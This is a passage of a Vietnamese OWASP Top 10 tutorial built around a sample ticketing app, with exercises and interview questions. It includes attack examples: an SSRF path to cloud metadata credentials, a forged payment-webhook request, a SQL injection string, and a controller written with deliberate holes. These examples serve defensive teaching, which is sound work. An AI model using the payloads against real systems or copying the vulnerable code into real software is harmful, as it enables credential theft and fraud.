Ví dụ khác: vụ lộ dữ liệu Equifax (2017) bắt nguồn từ một lỗ hổng Apache Struts đã có bản vá từ trước nhưng chưa được cập nhật.

### 9.2. Phòng thủ

- **SCA** (Software Composition Analysis: phân tích thành phần phần mềm): Dependabot, OWASP Dependency-Check, Trivy quét `pom.xml` và cây phụ thuộc, so với cơ sở dữ liệu CVE. Chạy trong CI, chặn merge khi có CVE mức cao ([G8.05](05-bao-mat-api-supply-chain.md)).
- **SBOM** (Software Bill of Materials: danh sách mọi thành phần trong bản build). Có SBOM thì câu hỏi "có dùng Log4j không" trả lời trong vài giây.
- **Cập nhật đều đặn**, theo nhịp nhỏ. Dùng Spring Boot BOM để các phiên bản thư viện đi cùng nhau đã được kiểm thử. Nâng cấp từ bản cũ 3 năm khó hơn nhiều so với nâng cấp mỗi tháng.
- **Gỡ thứ không dùng**: mỗi dependency là một bề mặt tấn công.
- Đọc output `mvn dependency:tree` ít nhất một lần để biết mình thật sự kéo về những gì ([G1.04](../gd1-cong-cu/04-maven.md)).

---

## 10. A07 — Identification and Authentication Failures

### 10.1. Kịch bản: credential stuffing đêm mở bán

**Credential stuffing** là thử hàng loạt cặp email/mật khẩu bị lộ từ trang **khác**, dựa vào việc người dùng dùng lại mật khẩu.

```
Bước 1. Kẻ tấn công có danh sách 1 triệu cặp email/mật khẩu lộ từ một diễn đàn.
Bước 2. Gửi POST /login với từng cặp, xoay vòng qua hàng nghìn IP.
Bước 3. Giả sử 0,5% khớp → 5.000 tài khoản TicketHub bị chiếm.
Bước 4. Dùng các tài khoản đó mua vé bằng phương thức thanh toán đã lưu, hoặc đổi email để chiếm hẳn.
```

Nhớ lại bài lab: **thẻ ATM sai PIN 5 lần thì bị khóa**. Nhưng ở đây mỗi tài khoản chỉ bị thử **một** lần, nên khóa theo tài khoản không chặn được. Phải nhìn ở mức toàn hệ thống: tỷ lệ đăng nhập thất bại tăng đột biến, nhiều tài khoản khác nhau từ cùng dải IP.

### 10.2. Các dạng khác

- Cho phép mật khẩu yếu hoặc nằm trong danh sách mật khẩu đã lộ.
- Không chống dò mật khẩu (không giới hạn số lần thử).
- Thông báo lỗi khác nhau cho "email không tồn tại" và "sai mật khẩu" (lộ danh sách tài khoản).
- **Session fixation**: không đổi session ID sau khi đăng nhập (bạn đã làm trong lab).
- Token không hết hạn, không thu hồi được, không kiểm tra chữ ký hoặc chấp nhận `alg: none`.
- Không có MFA cho tài khoản quyền cao (organizer, admin).

### 10.3. Phòng thủ

Toàn bộ là nội dung của [G8.02 Xác thực](02-authentication.md). Tóm tắt: dùng nhà cung cấp danh tính (Keycloak) qua OIDC thay vì tự xây; hash mật khẩu chậm; rate limit theo tài khoản **và** theo IP; kiểm tra mật khẩu với danh sách đã lộ; MFA cho organizer và admin; access token ngắn hạn.

---

## 11. A08 — Software and Data Integrity Failures

Nhóm này nói về việc **tin một thứ mà không xác minh nó đến từ đâu và có bị sửa không**: bản cập nhật, artifact trong CI, dữ liệu được deserialize, webhook.

### 11.1. Kịch bản: webhook thanh toán giả

M7 có webhook thanh toán: khi khách trả tiền xong, cổng thanh toán gọi `POST /webhooks/payment` để báo kết quả. Phiên bản ngây thơ:

```java
// ❌ Trích đoạn minh họa lỗi
@PostMapping("/webhooks/payment")
void onPayment(@RequestBody PaymentEvent event) {
  if (event.status() == PaymentStatus.PAID) {
    confirmBooking.handle(event.bookingId());     // tin luôn nội dung body
  }
}
```

```
Bước 1. Kẻ tấn công giữ ghế A1, A2 → có booking B-901 đang chờ thanh toán.
Bước 2. Không thanh toán. Tự gửi:
          POST /webhooks/payment  {"bookingId":"B-901","status":"PAID","amount":0}
Bước 3. TicketHub xác nhận booking. Vé miễn phí.
```

Endpoint webhook **phải công khai** (cổng thanh toán gọi từ Internet), nên không bảo vệ bằng đăng nhập được. Cách đúng là **xác minh chữ ký**: cổng thanh toán và TicketHub chia sẻ một secret; cổng tính `HMAC-SHA256(secret, timestamp + "." + body)` và gửi trong header. TicketHub tính lại và so sánh. Đây chính là cơ chế bạn đã dùng để ký JWT bằng HMAC trong lab, chỉ áp dụng cho một body tùy ý. (Định dạng header cụ thể tùy cổng thanh toán; đọc tài liệu của cổng bạn dùng.)

Ba chi tiết phân biệt người làm đúng với người làm "gần đúng":

1. **Tính HMAC trên body thô** (byte nhận được), không phải trên object đã parse rồi serialize lại. JSON serialize lại có thể đổi thứ tự khóa, khoảng trắng, và chữ ký sẽ lệch.
2. **So sánh bằng hàm thời gian hằng** (`MessageDigest.isEqual`), không dùng `String.equals`. Hàm so sánh thường có thể dừng ngay ở ký tự khác đầu tiên, nên thời gian phản hồi lộ ra "đúng được bao nhiêu ký tự", về lý thuyết đủ để dò dần chữ ký (timing attack).
3. **Kiểm tra timestamp** (ví dụ lệch không quá 5 phút) và **idempotency** theo mã sự kiện, để kẻ nghe lén không **phát lại** (replay) một webhook hợp lệ cũ ([G4.12](../gd4-backend/12-idempotency-retry.md)).

Thêm một lớp: không tin `amount` trong webhook; đối chiếu với số tiền của booking trong DB, hoặc gọi API của cổng thanh toán để hỏi lại trạng thái giao dịch.

### 11.2. Insecure deserialization

Java có cơ chế serialize object thành byte (`ObjectOutputStream`) và đọc lại (`ObjectInputStream.readObject`). Khi **đọc lại**, JVM tạo object của **bất kỳ class serializable nào có trên classpath** mà luồng byte yêu cầu, và chạy một số method của chúng (`readObject` tự định nghĩa...). Kẻ tấn công ghép các class có sẵn trong thư viện thành một "chuỗi gadget" để khi được deserialize sẽ chạy lệnh tùy ý.

Phòng: **không bao giờ** deserialize dữ liệu Java từ nguồn không tin cậy. Dùng JSON với DTO cụ thể. Nếu buộc phải dùng, cấu hình `ObjectInputFilter` (JEP 290) chỉ cho phép một danh sách class. Với Jackson, không bật kiểu đa hình mặc định (default typing) cho dữ liệu từ bên ngoài.

### 11.3. Toàn vẹn của pipeline

- Bảo vệ nhánh `main`, bắt buộc review ([ADR-0001](../../adr/0001-branching-strategy.md)).
- Ghim phiên bản GitHub Actions bên thứ ba bằng commit SHA thay vì tag có thể bị dời.
- Artifact (Docker image) được ký và xác minh trước khi deploy ([G6.02](../gd6-devops/02-ci-cd.md)).

---

## 12. A09 — Security Logging and Monitoring Failures

### 12.1. Kịch bản: bị dò 40.000 booking mà không ai biết

Quay lại mục 1.1. Lỗ hổng IDOR đã được vá sau hai tuần. Câu hỏi của sếp: "**Trong hai tuần đó, những booking nào đã bị đọc? Bởi ai? Có phải thông báo cho khách không?**"

Nếu log chỉ có `INFO GET /bookings/B-124 200 12ms`, không có ai gọi, bạn không trả lời được. Không biết phạm vi thì phải coi như **mọi** booking đã lộ.

### 12.2. Log gì, không log gì

| Nên log (sự kiện bảo mật) | Không bao giờ log |
|---|---|
| Đăng nhập thành công/thất bại (mã người dùng, IP, thời điểm) | Mật khẩu, kể cả mật khẩu sai |
| Truy cập bị từ chối (401/403/404 do kiểm tra quyền) | Access token, refresh token, session ID đầy đủ |
| Thay đổi quyền, đổi email, đổi mật khẩu, bật/tắt MFA | Số thẻ, mã CVV |
| Hành động của admin | Secret webhook, khóa ký |
| Webhook có chữ ký sai | Toàn bộ body request (có thể chứa dữ liệu cá nhân) |

Mỗi dòng log bảo mật nên có **ai** (`sub`), **làm gì**, **với cái gì**, **kết quả**, **trace ID** để nối với request ([G7.01](../gd7-giam-sat/01-logging.md)).

### 12.3. Cảnh báo, không chỉ log

Log mà không ai đọc thì gần như bằng không có log. Biến log thành **cảnh báo** ([G7.03](../gd7-giam-sat/03-health-alerting.md)):

- Một khách nhận hơn 20 lần 404 trên `/bookings/*` trong 1 phút → dấu hiệu dò ID.
- Tỷ lệ đăng nhập thất bại toàn hệ thống tăng gấp 5 lần so với bình thường → credential stuffing.
- Bất kỳ webhook nào có chữ ký sai → cảnh báo ngay, vì đối tác thật hầu như không bao giờ gửi chữ ký sai.

Bản 2025 đổi tên nhóm này thành *Security Logging and **Alerting** Failures* chính vì lý do đó.

---

## 13. A10 — Server-Side Request Forgery (SSRF)

### 13.1. Kịch bản: poster sự kiện

Organizer tạo sự kiện có thể nhập **URL ảnh poster**. Server tải ảnh về, thu nhỏ, lưu lại. Phiên bản ngây thơ:

```java
// ❌ Trích đoạn minh họa lỗi
byte[] image = httpClient.send(
    HttpRequest.newBuilder(URI.create(posterUrl)).build(),
    HttpResponse.BodyHandlers.ofByteArray()).body();
```

Trên cloud (ví dụ AWS EC2), mỗi máy có một **dịch vụ metadata** ở địa chỉ link-local `169.254.169.254`, chỉ gọi được **từ bên trong** máy đó. Nó trả về thông tin máy và, nếu máy có IAM role, cả **credential tạm thời** của role đó.

```
Bước 1. Kẻ tấn công (có tài khoản organizer) nhập poster URL:
          http://169.254.169.254/latest/meta-data/iam/security-credentials/
Bước 2. Server TicketHub, đang chạy TRONG cloud, gọi địa chỉ đó. Lời gọi hợp lệ
        vì nó xuất phát từ bên trong máy.
Bước 3. Response chứa tên role. Gọi tiếp .../security-credentials/<tên-role>
        → AccessKeyId, SecretAccessKey, Token.
Bước 4. Nếu app trả lỗi "ảnh không hợp lệ: <nội dung response>", kẻ tấn công đọc
        được credential. Với quyền của role, họ đọc bucket chứa dữ liệu khách.
```

Vụ lộ dữ liệu Capital One năm 2019 (khoảng 100 triệu khách hàng) đi theo đúng mô hình này: SSRF tới dịch vụ metadata, lấy credential, đọc S3.

Bản chất: server đứng **bên trong** ranh giới tin cậy (mục 2.3), và kẻ tấn công **mượn vị trí** đó để gọi những nơi họ không gọi được trực tiếp: metadata cloud, Redis nội bộ, trang admin chỉ mở cho mạng nội bộ.

### 13.2. Phòng thủ nhiều lớp

**Lớp 1, ứng dụng: allowlist và chặn địa chỉ nội bộ.** Đoạn sau đã chạy thử với JDK 21:

```java
import java.net.InetAddress;
import java.net.URI;
import java.util.Set;

public class SsrfCheck {

  static final Set<String> ALLOWED_HOSTS = Set.of("images.tickethub.example", "cdn.partner.example");

  /** Chỉ cho tải ảnh từ host trong danh sách, qua https, và IP phân giải ra không phải địa chỉ nội bộ. */
  static void check(String url) throws Exception {
    URI uri = URI.create(url);
    if (!"https".equals(uri.getScheme())) {
      throw new SecurityException("chỉ chấp nhận https");
    }
    if (uri.getHost() == null || !ALLOWED_HOSTS.contains(uri.getHost())) {
      throw new SecurityException("host không nằm trong danh sách cho phép: " + uri.getHost());
    }
    for (InetAddress a : InetAddress.getAllByName(uri.getHost())) {
      if (a.isLoopbackAddress() || a.isSiteLocalAddress() || a.isLinkLocalAddress() || a.isAnyLocalAddress()) {
        throw new SecurityException("host trỏ vào địa chỉ nội bộ: " + a.getHostAddress());
      }
    }
  }
}
```

Các method của `InetAddress` phân loại địa chỉ như sau (kết quả chạy thật):

| Địa chỉ | `isLoopbackAddress` | `isSiteLocalAddress` | `isLinkLocalAddress` | Ý nghĩa |
|---|---|---|---|---|
| `169.254.169.254` | false | false | **true** | Metadata cloud |
| `10.0.0.5` | false | **true** | false | Mạng nội bộ |
| `192.168.1.1` | false | **true** | false | Mạng nội bộ |
| `127.0.0.1` | **true** | false | false | Chính máy này |
| `8.8.8.8` | false | false | false | Internet công khai |

Vì sao cần **cả** allowlist host **và** kiểm tra IP? Một host trong allowlist có thể bị trỏ DNS về IP nội bộ (do cấu hình sai hoặc bị chiếm). Và kiểm tra IP vẫn chưa kín hoàn toàn: kỹ thuật **DNS rebinding** cho DNS trả IP công khai lúc bạn kiểm tra, rồi IP nội bộ lúc HTTP client kết nối thật. Cách chặt hơn là kết nối thẳng tới IP đã kiểm tra, hoặc dùng lớp 2.

**Lớp 2, hạ tầng:** cho mọi request đi ra ngoài qua một **egress proxy** chỉ cho phép domain cụ thể; firewall chặn app gọi `169.254.169.254`.

**Lớp 3, cloud:** AWS **IMDSv2** bắt buộc lấy session token bằng một request `PUT` có header riêng trước khi đọc metadata, nên một lời gọi `GET` đơn giản qua SSRF không còn đọc được.

**Lớp 4, thiết kế:** không trả nội dung response của URL ngoài về cho người dùng; tốt hơn nữa, cho organizer **upload file** thay vì nhập URL.

---

## 14. Xử lý lỗi và header an toàn

### 14.1. Lỗi trả về không được lộ nội tạng

```json
// ❌ Lộ tên bảng, tên driver, đường dẫn code: bản đồ cho kẻ tấn công
{"error": "org.postgresql.util.PSQLException: relation \"bookings\" does not exist at io.tickethub.infrastructure..."}

// ✅ Problem Details (RFC 9457): thông báo chung, có mã để tra log
{"type": "about:blank", "title": "Internal Server Error", "status": 500, "traceId": "4bf92f3577b34da6"}
```

Spring 6 có sẵn kiểu `ProblemDetail` cho định dạng này. Chi tiết lỗi đầy đủ nằm trong log, nối với response qua `traceId` ([G4.01](../gd4-backend/01-rest-api.md)). Đây cũng là tinh thần của A10:2025 *Mishandling of Exceptional Conditions*: lỗi bất ngờ phải được xử lý **đóng** và **kín**.

### 14.2. Header an toàn

| Header | Chống | Ghi chú |
|---|---|---|
| `Strict-Transport-Security` | Hạ cấp xuống HTTP | Chỉ có tác dụng khi phục vụ qua HTTPS |
| `Content-Security-Policy` | XSS, chèn script lạ | Phải tự viết theo trang của mình |
| `X-Content-Type-Options: nosniff` | Trình duyệt đoán sai kiểu file | |
| `X-Frame-Options: DENY` hoặc CSP `frame-ancestors` | Clickjacking (nhúng trang vào iframe để lừa bấm) | |
| `Cache-Control: no-store` | Proxy/trình duyệt lưu response chứa dữ liệu cá nhân | Cho `/bookings/*` |

Spring Security thêm sẵn một số header mặc định (cache control, nosniff, frame options, HSTS khi request là HTTPS). Content-Security-Policy thì bạn phải tự cấu hình vì nó phụ thuộc vào trang của bạn.

---

## 15. Công cụ: ai tìm ra lỗi nào?

| Loại | Viết tắt của | Làm gì | Bắt tốt | Bỏ sót | Ví dụ |
|---|---|---|---|---|---|
| **SAST** | Static Application Security Testing | Đọc mã nguồn tìm mẫu nguy hiểm | Nối chuỗi SQL, `ObjectInputStream`, `Random` cho token | Lỗi logic phân quyền (A01), lỗi thiết kế | SpotBugs + Find Security Bugs, Semgrep, CodeQL |
| **SCA** | Software Composition Analysis | Đối chiếu dependency với CVE | A06 | Lỗi trong code của bạn | Dependabot, Trivy, OWASP Dependency-Check |
| **DAST** | Dynamic Application Security Testing | Tấn công app đang chạy từ bên ngoài | Header thiếu, XSS phản chiếu, cấu hình sai | Endpoint cần ngữ cảnh nghiệp vụ | ZAP |
| **Test tự viết** | | Test phân quyền, test webhook chữ ký sai | **A01**, A04, A08 theo nghiệp vụ | Những gì bạn không nghĩ ra | JUnit, Spring Security Test |
| **Threat modeling** | | Phân tích trên giấy trước khi code | **A04** | | STRIDE ([G8.06](06-threat-modeling.md)) |

Điểm quan trọng: **không công cụ tự động nào tìm được A01 một cách đáng tin**, vì công cụ không biết booking B-124 "đáng lẽ" thuộc về ai. Lỗi số 1 chủ yếu bị bắt bởi test do chính bạn viết. Đây là lý do M7 yêu cầu ma trận test phân quyền ([G8.03](03-authorization.md)).

---

## 16. Luyện tập

Làm trên giấy hoặc file nháp **ngoài repo**. Không cần Spring cho các bài này.

### Bài 1: Soi lỗ hổng trong một controller

Đọc đoạn code sau (minh họa, không chạy). Tìm **ít nhất 6** lỗ hổng, ghi mã OWASP 2021 cho từng cái và cách sửa.

```java
@RestController
class BookingController {

  @GetMapping("/bookings/{id}")
  Booking get(@PathVariable String id) {
    return repo.findById(id).orElseThrow();
  }

  @PostMapping("/bookings/{id}/cancel")
  void cancel(@PathVariable String id, @RequestBody CancelRequest req) {
    Booking b = repo.findById(id).orElseThrow();
    if (b.getCustomerId().equals(req.customerId())) {
      b.cancel();
      repo.save(b);
    }
  }

  @GetMapping("/bookings")
  List<Booking> search(@RequestParam String customer, @RequestParam String sort) {
    return jdbc.query("SELECT * FROM bookings WHERE customer_id = '" + customer
        + "' ORDER BY " + sort, mapper);
  }

  @PatchMapping("/me")
  User updateMe(@RequestBody User body) {
    log.info("Cập nhật user {} với mật khẩu {}", body.getEmail(), body.getPassword());
    return userRepo.save(body);
  }

  @ExceptionHandler(Exception.class)
  ResponseEntity<String> onError(Exception e) {
    return ResponseEntity.status(500).body(e.toString() + Arrays.toString(e.getStackTrace()));
  }
}
```

<details>
<summary>🔑 Lời giải</summary>

| # | Chỗ | Mã | Vì sao | Sửa |
|---|---|---|---|---|
| 1 | `get` | A01 (IDOR) | Không kiểm tra booking thuộc người gọi | Tải theo `(id, customerId từ token)`, không khớp → 404 |
| 2 | `get` trả entity `Booking` | A01/A02 | Lộ mọi trường của entity, kể cả trường nội bộ | Trả DTO `BookingResponse` có chọn lọc |
| 3 | `cancel` dùng `req.customerId()` | A01 | `customerId` lấy từ **body**, kẻ tấn công gửi ID của nạn nhân | Lấy từ token đã xác minh |
| 4 | `cancel` không khớp thì im lặng trả 200 | A01 / A09 | Không báo lỗi, không log lần bị từ chối | Trả 404 và log sự kiện bị từ chối |
| 5 | `search` nối `customer` | A03 | SQL injection qua `customer` | Tham số `?` |
| 6 | `search` nối `sort` | A03 | Injection qua `ORDER BY`, tham số không thay tên cột được | Allowlist cột (mục 6.3) |
| 7 | `search` nhận `customer` từ query | A01 | Ai cũng liệt kê được booking của người khác | Bỏ tham số, dùng người gọi trong token |
| 8 | `updateMe` bind `User` | A01 (mass assignment) | Body có `"role":"ADMIN"` là leo thang quyền | DTO chỉ có trường cho phép sửa |
| 9 | `updateMe` không xác định "me" | A01 | Lưu bất kỳ user nào có `id` trong body | Lấy user từ token, chỉ sửa user đó |
| 10 | Log mật khẩu | A09 / A02 | Mật khẩu nằm trong log, ai đọc log cũng thấy | Không bao giờ log mật khẩu |
| 11 | `onError` trả stack trace | A05 | Lộ cấu trúc nội bộ | `ProblemDetail` + `traceId` |

Nếu bạn tìm được 6 trở lên và đúng mã, bạn đã nắm được cách "đọc code bằng mắt kẻ tấn công".

</details>

### Bài 2: Tự in ra câu SQL bị tiêm

Viết `Injection.java` (file nháp) với hàm `String build(String name)` nối chuỗi như mục 6.1. Chạy với ba đầu vào: `Rock Night`, `x' OR '1'='1`, `Rock 'n' Roll`.

Kết quả mong đợi:

```
SELECT * FROM events WHERE name = 'Rock Night'
SELECT * FROM events WHERE name = 'x' OR '1'='1'
SELECT * FROM events WHERE name = 'Rock 'n' Roll'
```

Câu hỏi: dòng thứ ba cho thấy điều gì, dù người dùng không hề có ý xấu?

<details>
<summary>Đáp án</summary>

Câu thứ ba **sai cú pháp SQL** (dấu nháy trong "Rock 'n' Roll" đóng chuỗi giữa chừng). Nối chuỗi không chỉ là lỗ hổng bảo mật mà còn là **bug thường**: một sự kiện tên có dấu nháy làm endpoint trả 500. Tham số hóa sửa được cả hai vấn đề cùng lúc.

</details>

### Bài 3: Chặn SSRF

Chép `SsrfCheck` ở mục 13.2 vào file nháp, thêm `main` gọi `check` với từng URL dưới đây, bắt `SecurityException` và in `OK` hoặc `CHẶN` kèm thông điệp:

| URL | Kết quả mong đợi | Bị chặn bởi luật nào |
|---|---|---|
| `http://169.254.169.254/latest/meta-data/` | CHẶN | scheme không phải https |
| `https://169.254.169.254/` | CHẶN | host không trong allowlist |
| `https://evil.example/x.png` | CHẶN | host không trong allowlist |
| `https://localhost/x.png` | CHẶN | host không trong allowlist |

(Không có máy chủ thật `images.tickethub.example`, nên trường hợp OK sẽ ném `UnknownHostException` khi phân giải DNS. Đó là bình thường.)

Câu hỏi mở rộng: vì sao **thứ tự** kiểm tra (scheme → host → IP) quan trọng?

<details>
<summary>Đáp án</summary>

Kiểm tra rẻ và chắc chắn trước (so chuỗi scheme, tra `Set` host), kiểm tra đắt và có thể bị thao túng sau (phân giải DNS). Nếu phân giải DNS trước, kẻ tấn công có thể khiến server **gửi truy vấn DNS** tới domain họ điều khiển, tức là đã có một dạng tương tác ra ngoài (đủ để dò xem server có xử lý URL hay không) trước khi bị chặn.

</details>

### Bài 4: Xếp sự cố vào nhóm

Ghép mỗi sự cố với một mã OWASP 2021:

1. Organizer A sửa được giá vé sự kiện của organizer B qua `PUT /events/{id}`.
2. Một thư viện xử lý ảnh trong `pom.xml` có CVE cho phép chạy code từ file ảnh độc.
3. Không ai nhận ra có 10.000 lượt đăng nhập thất bại mỗi giờ trong ba ngày.
4. Khách giữ 8 ghế, hủy, giữ lại liên tục 1.000 lần/phút để làm sơ đồ ghế nhấp nháy, khách khác không chọn được.
5. Secret ký JWT là `secret`, bị dò ra bằng từ điển.
6. Mô tả sự kiện chứa `<script>` chạy trên trình duyệt khách.
7. Staging trả header phiên bản server, kèm trang lỗi mặc định có stack trace.

<details>
<summary>Đáp án</summary>

1 → **A01** (thiếu kiểm tra đối tượng). 2 → **A06**. 3 → **A09**. 4 → **A04** (thiếu giới hạn nghiệp vụ và rate limit, không có dòng code nào "sai"). 5 → **A02** (khóa yếu) và có thể tính **A07** (token giả được); điều này cho thấy các nhóm chồng lên nhau, chọn nhóm theo **nguyên nhân gốc**. 6 → **A03** (XSS). 7 → **A05**.

</details>

### Bài 5: Checklist cho `POST /holds`

Viết checklist OWASP (10 dòng, mỗi nhóm một dòng, cột "Áp dụng? / Biện pháp / Test chứng minh") cho endpoint giữ ghế `POST /holds` với body `{"eventId":"E-1","seats":["A1","A2"]}`. Nhóm nào không áp dụng thì ghi "không áp dụng, vì...".

<details>
<summary>🔑 Lời giải tham khảo</summary>

| Nhóm | Áp dụng? | Biện pháp | Test chứng minh |
|---|---|---|---|
| A01 | Có | Cần đăng nhập, role `CUSTOMER`; `customerId` từ token; sự kiện phải đang mở bán | Không token → 401; token organizer → 403 |
| A02 | Có | Chỉ HTTPS; response không chứa dữ liệu cá nhân của khách khác | Kiểm tra cấu hình HSTS |
| A03 | Có | Validate `SeatCode` bằng value object; truy vấn tham số hóa | `seats: ["A1' OR '1'='1"]` → 400 (`InvalidInputException`) |
| A04 | **Có, quan trọng nhất** | Tối đa 8 ghế/lượt; 1 lượt giữ đang hoạt động/khách/sự kiện; rate limit | Lượt giữ 9 ghế → 400; lượt giữ thứ hai → 409 |
| A05 | Có | Lỗi trả `ProblemDetail`, không stack trace | Gây lỗi DB trong test → body không chứa "PSQLException" |
| A06 | Gián tiếp | SCA trong CI cho toàn project | CI xanh với Trivy/Dependabot |
| A07 | Có | Token ngắn hạn, xác minh chữ ký, `iss`, `aud`, `exp` | Token hết hạn → 401 |
| A08 | Không trực tiếp | Không deserialize Java; chỉ nhận JSON vào DTO | |
| A09 | Có | Log lượt giữ bị từ chối do giới hạn, có `sub`, `eventId` | Kiểm tra log có trường `sub` |
| A10 | Không áp dụng | Endpoint không gọi URL nào do người dùng cung cấp | |

</details>

---

## 17. Áp dụng vào TicketHub: M7

Đầu ra M7 theo [Roadmap](../../SWE-Roadmap.md): **threat model và checklist OWASP**. Phần này là các quyết định, không phải code hoàn chỉnh.

### 17.1. Quyết định 1: checklist nằm ở đâu?

| Phương án | Ưu | Nhược |
|---|---|---|
| Một file checklist viết một lần | Dễ làm | Lỗi thời ngay khi có endpoint mới |
| **Mục "Bảo mật" trong PR template**, mỗi PR có endpoint mới phải điền | Kiểm tra đúng lúc code thay đổi | Dễ thành "tick cho có" nếu reviewer không hỏi lại |
| Chỉ dựa vào công cụ tự động | Không tốn công người | Không bắt được A01, A04 (mục 15) |

Đề xuất: **file checklist tổng** (bảng endpoint × 10 nhóm như Bài 5) **cộng** một mục ngắn trong PR template: "Endpoint mới? Đã thêm dòng vào ma trận phân quyền và checklist chưa?".

### 17.2. Quyết định 2: test nào bắt buộc ở M7?

| # | Nhóm | Test |
|---|---|---|
| 1 | A01 | Ma trận phân quyền tham số hóa cho mọi endpoint ([G8.03](03-authorization.md)) |
| 2 | A01 | Khách A không xem/hủy được booking của khách B → 404 |
| 3 | A03 | Tham số `sort` ngoài allowlist → 400 |
| 4 | A04 | Vượt giới hạn ghế/lượt giữ → 400; vượt rate limit → 429 |
| 5 | A05 | Profile `prod`: `/actuator/env`, `/actuator/heapdump` → 404 |
| 6 | A05 | Lỗi 500 không chứa tên class Java trong body |
| 7 | A07 | Token hết hạn, sai chữ ký, sai `aud`, `alg: none` → 401 ([G8.02](02-authentication.md)) |
| 8 | A08 | Webhook không có chữ ký, chữ ký sai, timestamp cũ → từ chối; gửi lại cùng sự kiện → không xác nhận hai lần |
| 9 | A09 | Lần truy cập bị từ chối sinh một dòng log có `sub` và `traceId` |
| 10 | A10 | (Nếu có tính năng URL poster) URL tới `169.254.169.254` → 400 |

### 17.3. Quyết định 3: công cụ trong CI

- **SCA**: Dependabot (có sẵn trên GitHub) + Trivy quét image.
- **SAST**: SpotBugs với plugin Find Security Bugs chạy cùng `mvn verify`.
- **DAST**: ZAP baseline scan trên staging sau mỗi lần deploy. Giai đoạn đầu chỉ báo cáo, không chặn deploy, để tránh dương tính giả làm tắc pipeline.

### 17.4. Ghi chú cho PR

```markdown
### Bảo mật (OWASP 2021)
- A01: GET /bookings/{id} tải theo (id, customerId từ token); khác chủ → 404. Test: BookingAccessTest.
- A03: sort dùng allowlist {name, date, price}. Test: sort=foo → 400.
- A09: log "booking.access.denied" có sub, bookingId, traceId.
- Không áp dụng: A10 (endpoint không gọi URL ngoài).
```

---

## 18. Sai lầm hay gặp

| Sai lầm | Vì sao sai | Cách đúng |
|---|---|---|
| Chỉ ẩn nút trên giao diện | Kẻ tấn công gọi thẳng API, không cần giao diện | Kiểm tra ở server |
| Nối chuỗi SQL "vì đã validate" | An toàn phụ thuộc vào một luật ở chỗ khác, dễ bị nới | Luôn tham số hóa; allowlist cho tên cột |
| Escape lúc nhận dữ liệu | Chưa biết dữ liệu sẽ in ở ngữ cảnh nào | Escape lúc in ra, theo ngữ cảnh |
| Trả stack trace ra client | Lộ bản đồ nội bộ (A05) | `ProblemDetail` + `traceId` |
| Dùng UUID rồi bỏ kiểm tra quyền | ID khó đoán vẫn lộ qua log, link chia sẻ, lịch sử trình duyệt | UUID **và** kiểm tra đối tượng |
| So sánh chữ ký bằng `equals` | Có thể lộ thông tin qua thời gian phản hồi | `MessageDigest.isEqual` |
| Log mọi thứ "cho chắc" | Log thành kho dữ liệu nhạy cảm thứ hai | Danh sách những gì không được log |
| "Hệ thống nhỏ, ai thèm tấn công" | Bot quét tự động mọi IP | Coi mọi thứ trên Internet là mục tiêu |
| Tin công cụ quét là đủ | Công cụ không hiểu nghiệp vụ, bỏ sót A01, A04 | Test phân quyền tự viết + threat modeling |
| Bắt `Exception` rồi cho qua | Thất bại mở | Thất bại đóng: từ chối và log |

---

## 19. Câu hỏi phỏng vấn

<details>
<summary><b>Q1.</b> Vì sao Broken Access Control đứng đầu OWASP 2021, và vì sao công cụ tự động khó phát hiện nó?</summary>

Vì phân quyền là **luật nghiệp vụ riêng của từng endpoint**, phải viết tay ở mọi nơi, trong khi xác thực chỉ cần làm một lần ở filter chung. Mỗi endpoint mới là một cơ hội để quên. Công cụ tự động không biết "booking B-124 đáng lẽ thuộc về ai", nên một response 200 với dữ liệu của người khác trông hoàn toàn hợp lệ với nó. Cách bắt đáng tin là test phân quyền dạng ma trận (vai trò × endpoint × chủ sở hữu) và code review có câu hỏi cụ thể "kiểm tra đối tượng ở đâu?".

</details>

<details>
<summary><b>Q2.</b> Giải thích vì sao prepared statement chống được SQL injection. Có trường hợp nào nó không giúp?</summary>

Câu lệnh được gửi và phân tích cú pháp **trước**, dữ liệu được gửi **riêng** và gắn vào chỗ đã định là "một giá trị". Dữ liệu không đi qua bộ phân tích cú pháp SQL, nên không đổi được cấu trúc câu. Trường hợp không giúp: tên cột, tên bảng, từ khóa (`ORDER BY`, `ASC/DESC`), vì tham số chỉ thay được giá trị. Khi đó dùng allowlist ánh xạ sang hằng số. Ngoài ra, nối chuỗi trong JPQL/HQL hay SQL động trong stored procedure vẫn bị injection dù ở tầng Java có dùng `PreparedStatement`.

</details>

<details>
<summary><b>Q3.</b> SSRF là gì? Vì sao nó đặc biệt nguy hiểm trên cloud?</summary>

Server bị lừa gửi request tới địa chỉ do kẻ tấn công chọn. Nguy hiểm vì server đứng **bên trong** mạng tin cậy: gọi được dịch vụ metadata (`169.254.169.254`) để lấy credential tạm thời của IAM role, gọi được dịch vụ nội bộ không có xác thực. Phòng nhiều lớp: allowlist domain, chặn địa chỉ nội bộ sau khi phân giải DNS (cẩn thận DNS rebinding), egress proxy, IMDSv2, không trả nội dung response về client.

</details>

<details>
<summary><b>Q4.</b> Insecure Design khác gì lỗi cài đặt? Cho ví dụ trong hệ thống bán vé.</summary>

Lỗi cài đặt: thiết kế đúng nhưng code sai (quên kiểm tra quyền); sửa vài dòng. Lỗi thiết kế: code làm đúng đặc tả nhưng đặc tả không tính tới kẻ xấu; sửa phải đổi luật nghiệp vụ. Ví dụ: không giới hạn số ghế mỗi lượt giữ, bot giữ hết ghế, để hết hạn, rồi giữ lại liên tục. Phát hiện bằng threat modeling và abuse case trước khi code, phòng bằng giới hạn nghiệp vụ, rate limit, hàng chờ vào cửa.

</details>

<details>
<summary><b>Q5.</b> Webhook thanh toán là endpoint công khai. Bạn bảo vệ nó thế nào?</summary>

Không dùng đăng nhập được, nên xác minh **nguồn gốc và toàn vẹn** bằng chữ ký HMAC với secret chia sẻ: tính trên body thô, so sánh thời gian hằng. Chống phát lại bằng timestamp (lệch tối đa vài phút) và idempotency theo mã sự kiện. Không tin số tiền trong body, đối chiếu với booking hoặc hỏi lại API của cổng thanh toán. Log và cảnh báo mọi chữ ký sai. Nếu cổng hỗ trợ, thêm allowlist IP nguồn như một lớp phụ.

</details>

<details>
<summary><b>Q6.</b> OWASP Top 10 bản 2025 khác bản 2021 ở điểm nào đáng chú ý?</summary>

